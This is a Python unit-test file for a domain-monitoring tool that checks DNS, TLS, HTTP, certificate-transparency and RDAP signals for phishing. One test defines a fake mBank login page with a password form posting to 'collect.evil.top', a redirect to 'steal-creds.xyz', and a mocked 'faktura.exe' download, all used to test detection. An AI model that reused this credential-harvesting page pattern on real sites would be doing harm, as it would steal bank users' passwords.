"""Offline unit tests for passive collectors (DNS, TLS, HTTP, crt.sh, RDAP)."""

from __future__ import annotations

import socket
import ssl
from datetime import datetime, timedelta, timezone

import dns.exception
import dns.resolver
import httpx
import pytest

from domwatch.collectors.ct_subdomains import (
    collect_subdomains,
    parse_crtsh_entries,
    summarize_crtsh_history,
)
from domwatch.collectors.dns_check import collect_dns, parse_dmarc, parse_spf
from domwatch.collectors.http_check import collect_http
from domwatch.collectors.rdap_check import collect_rdap, parse_rdap_payload
from domwatch.collectors.tls_check import collect_tls


@pytest.mark.parametrize(
    ("records", "expected_policy"),
    [
        (["v=spf1 include:_spf.example.com -all"], "-all"),
        (["v=spf1 mx ~all"], "~all"),
        (["v=spf1 +all"], "+all"),
        (["v=spf1 ?all"], "?all"),
        (["v=spf1 redirect=_spf.example.com"], "redirect"),
        (["v=spf1 include:_spf.example.com"], "unspecified"),
        (["google-site-verification=abc"], "missing"),
    ],
)
def test_parse_spf_policies(records: list[str], expected_policy: str) -> None:
    _, policy = parse_spf(records)
    assert policy == expected_policy


@pytest.mark.parametrize(
    ("records", "expected_policy"),
    [
        (["v=DMARC1; p=reject; rua=mailto:sec@example.com"], "reject"),
        (["v=DMARC1; pct=100; p=QUARANTINE"], "quarantine"),
        (["v=DMARC1; p=none"], "none"),
        (["v=DMARC1; rua=mailto:sec@example.com"], "unknown"),
        ([], "missing"),
    ],
)
def test_parse_dmarc_policies(records: list[str], expected_policy: str) -> None:
    _, policy = parse_dmarc(records)
    assert policy == expected_policy


def test_parse_crtsh_entries_dedup_wildcard_sort() -> None:
    entries = [
        {"name_value": "*.api.example.com\napi.example.com\nexample.com", "not_before": "2020-01-15T00:00:00"},
        {"name_value": "WWW.Example.com.\nmail.example.com\notherdomain.org", "not_before": "2024-06-01T00:00:00"},
        {"name_value": "user@example.com\ninvalid host.example.com"},
    ]
    subdomains = parse_crtsh_entries(entries, "example.com")
    assert subdomains == [
        "api.example.com",
        "mail.example.com",
        "www.example.com",
    ]
    earliest, count = summarize_crtsh_history(entries)
    assert earliest is not None
    assert earliest.year == 2020
    assert count == 3


def test_dns_nxdomain_handled_without_crash(monkeypatch: pytest.MonkeyPatch) -> None:
    class FakeResolver:
        timeout = 8.0
        lifetime = 8.0

        def resolve(self, qname: str, rdtype: str) -> list[object]:
            raise dns.resolver.NXDOMAIN()

    monkeypatch.setattr(dns.resolver, "Resolver", FakeResolver)
    res = collect_dns("missing.invalid", timeout=2.0)
    assert res.error is not None
    assert "NXDOMAIN" in res.error


def test_dns_timeout_handled_without_crash(monkeypatch: pytest.MonkeyPatch) -> None:
    class FakeResolver:
        timeout = 8.0
        lifetime = 8.0

        def resolve(self, qname: str, rdtype: str) -> list[object]:
            raise dns.exception.Timeout()

    monkeypatch.setattr(dns.resolver, "Resolver", FakeResolver)
    res = collect_dns("slow.example.com", timeout=1.0)
    assert res.error is None
    assert any("TIMEOUT" in note for note in res.notes)


def test_dns_private_ip_and_spamhaus_dbl_handling(monkeypatch: pytest.MonkeyPatch) -> None:
    class FakeRdata:
        def __init__(self, val: str) -> None:
            self._val = val

        def __str__(self) -> str:
            return self._val

    class FakeResolver:
        timeout = 8.0
        lifetime = 8.0

        def resolve(self, qname: str, rdtype: str) -> list[object]:
            if qname == "evil-phish.test" and rdtype == "A":
                return [FakeRdata("127.0.0.1")]
            if qname == "evil-phish.test.dbl.spamhaus.org" and rdtype == "A":
                return [FakeRdata("127.0.1.4")]
            if qname == "rate-limited.org.dbl.spamhaus.org" and rdtype == "A":
                return [FakeRdata("127.255.255.254")]
            if qname == "rate-limited.org" and rdtype == "A":
                return [FakeRdata("93.184.216.34")]
            raise dns.resolver.NoAnswer()

    monkeypatch.setattr(dns.resolver, "Resolver", FakeResolver)
    monkeypatch.setattr("domwatch.collectors.dns_check.is_reserved_example_domain", lambda d: False)

    res_evil = collect_dns("evil-phish.test", timeout=2.0)
    assert res_evil.private_ips == ["127.0.0.1"]
    assert res_evil.dnsbl_hits == ["Spamhaus DBL (phishing)"]

    res_limited = collect_dns("rate-limited.org", timeout=2.0)
    assert res_limited.private_ips == []
    assert res_limited.dnsbl_hits == []


def test_tls_verification_error_and_timeout(monkeypatch: pytest.MonkeyPatch) -> None:
    def raise_cert_error(*args: object, **kwargs: object) -> object:
        raise ssl.SSLCertVerificationError("self-signed certificate")

    monkeypatch.setattr(socket, "create_connection", raise_cert_error)
    res_cert = collect_tls("selfsigned.example.com", timeout=2.0)
    assert res_cert.valid is False
    assert res_cert.error is not None
    assert "verification failed" in res_cert.error.lower()

    def raise_timeout(*args: object, **kwargs: object) -> object:
        raise TimeoutError("timed out")

    monkeypatch.setattr(socket, "create_connection", raise_timeout)
    res_timeout = collect_tls("timeout.example.com", timeout=2.0)
    assert res_timeout.valid is False
    assert res_timeout.error is not None
    assert "timed out" in res_timeout.error.lower()


def test_tls_deprecated_protocol_flagged(monkeypatch: pytest.MonkeyPatch) -> None:
    class FakeSSLSock:
        def __enter__(self) -> FakeSSLSock:
            return self

        def __exit__(self, *args: object) -> None:
            return None

        def version(self) -> str:
            return "TLSv1"

        def getpeercert(self) -> dict[str, object]:
            return {
                "notBefore": "Jan  1 00:00:00 2026 GMT",
                "notAfter": "Dec 31 23:59:59 2030 GMT",
                "subjectAltName": (("DNS", "legacy.example.com"),),
            }

    class FakeSock:
        def __enter__(self) -> FakeSock:
            return self

        def __exit__(self, *args: object) -> None:
            return None

        def settimeout(self, t: float) -> None:
            pass

    monkeypatch.setattr(socket, "create_connection", lambda *a, **kw: FakeSock())
    monkeypatch.setattr(
        ssl.SSLContext,
        "wrap_socket",
        lambda self, sock, server_hostname=None: FakeSSLSock(),
    )

    res = collect_tls("legacy.example.com", timeout=2.0)
    assert res.valid is True
    assert res.deprecated_protocol is True
    assert res.protocol_version == "TLSv1"
    assert res.san_count == 1


def test_http_timeout_handled_without_crash(monkeypatch: pytest.MonkeyPatch) -> None:
    class TimeoutClient:
        def __init__(self, *args: object, **kwargs: object) -> None:
            pass

        def __enter__(self) -> TimeoutClient:
            return self

        def __exit__(self, *args: object) -> None:
            return None

        def get(self, url: str) -> httpx.Response:
            raise httpx.ReadTimeout("timed out")

    monkeypatch.setattr(httpx, "Client", TimeoutClient)
    res = collect_http("timeout.example.com", timeout=1.5)
    assert res.error is not None
    assert "timed out" in res.error.lower()


def test_http_detects_dangerous_download_and_phishing_html(monkeypatch: pytest.MonkeyPatch) -> None:
    html_body = (
        b"<html><head><title>mBank - logowanie do serwisu</title>"
        b"<meta http-equiv='refresh' content='0;url=https://steal-creds.xyz/go'></head>"
        b"<body><form action='http://collect.evil.top/post' method='post'>"
        b"<input type='password' name='pass'></form></body></html>"
    )

    class MockClient:
        def __init__(self, *args: object, **kwargs: object) -> None:
            pass

        def __enter__(self) -> MockClient:
            return self

        def __exit__(self, *args: object) -> None:
            return None

        def get(self, url: str) -> httpx.Response:
            if url.startswith("http://"):
                redir = httpx.Response(
                    301,
                    request=httpx.Request("GET", url),
                    headers={"location": "https://login-portal.xyz/auth"},
                )
                return httpx.Response(
                    200,
                    request=httpx.Request("GET", "https://login-portal.xyz/auth"),
                    headers={"content-type": "text/html; charset=utf-8"},
                    content=html_body,
                    history=[redir],
                )
            return httpx.Response(200, request=httpx.Request("GET", url), content=html_body)

    monkeypatch.setattr(httpx, "Client", MockClient)
    res = collect_http("short.example.com", path_and_query="/abc")
    assert res.cross_domain_redirect is True
    assert res.final_domain == "login-portal.xyz"
    assert res.page_title == "mBank - logowanie do serwisu"
    assert res.has_password_form is True
    assert res.insecure_form_action is True
    assert res.external_form_action == "collect.evil.top"
    assert res.meta_refresh_url == "https://steal-creds.xyz/go"

    class DownloadClient(MockClient):
        def get(self, url: str) -> httpx.Response:
            return httpx.Response(
                200,
                request=httpx.Request("GET", "https://cdn.example.com/dl"),
                headers={
                    "content-type": "application/octet-stream",
                    "content-disposition": 'attachment; filename="faktura.exe"',
                },
                content=b"MZ...",
            )

    monkeypatch.setattr(httpx, "Client", DownloadClient)
    dl_res = collect_http("cdn.example.com", path_and_query="/dl")
    assert dl_res.dangerous_download is not None
    assert ".exe" in dl_res.dangerous_download


@pytest.mark.parametrize(
    ("status_code", "expected_fragment"),
    [
        (429, "429"),
        (503, "503"),
    ],
)
def test_crtsh_http_error_handled(
    monkeypatch: pytest.MonkeyPatch,
    status_code: int,
    expected_fragment: str,
) -> None:
    class ErrorClient:
        def __init__(self, *args: object, **kwargs: object) -> None:
            pass

        def __enter__(self) -> ErrorClient:
            return self

        def __exit__(self, *args: object) -> None:
            return None

        def get(self, url: str) -> httpx.Response:
            return httpx.Response(status_code=status_code, request=httpx.Request("GET", url))

    monkeypatch.setattr(httpx, "Client", ErrorClient)
    res = collect_subdomains("example.com", timeout=2.0)
    assert res.error is not None
    assert expected_fragment in res.error
    assert res.subdomains == []


def test_crtsh_skip_flag() -> None:
    res = collect_subdomains("example.com", skip=True)
    assert res.skipped is True
    assert res.subdomains == []
    assert res.error is None


def test_parse_rdap_payload_and_errors(monkeypatch: pytest.MonkeyPatch) -> None:
    now = datetime(2026, 12, 19, 12, 0, 0, tzinfo=timezone.utc)
    reg_time = (now - timedelta(days=3)).strftime("%Y-%m-%dT%H:%M:%SZ")
    payload = {
        "events": [
            {"eventAction": "registration", "eventDate": reg_time},
            {"eventAction": "expiration", "eventDate": "2027-12-16T12:00:00Z"},
        ],
        "status": ["clientHold", "clientTransferProhibited"],
        "secureDNS": {"delegationSigned": True},
        "entities": [
            {
                "roles": ["registrar"],
                "vcardArray": ["vcard", [["fn", {}, "text", "Example Registrar LLC"]]],
            }
        ],
    }
    parsed = parse_rdap_payload(payload, now=now)
    assert parsed.domain_age_days == 3
    assert parsed.hold_statuses == ["clientHold"]
    assert parsed.registrar == "Example Registrar LLC"
    assert parsed.dnssec_signed is True

    class NotFoundClient:
        def __init__(self, *args: object, **kwargs: object) -> None:
            pass

        def __enter__(self) -> NotFoundClient:
            return self

        def __exit__(self, *args: object) -> None:
            return None

        def get(self, url: str) -> httpx.Response:
            return httpx.Response(404, request=httpx.Request("GET", url))

    monkeypatch.setattr(httpx, "Client", NotFoundClient)
    res_404 = collect_rdap("missing-rdap.pl")
    assert res_404.error is not None
    assert "unavailable" in res_404.error.lower()
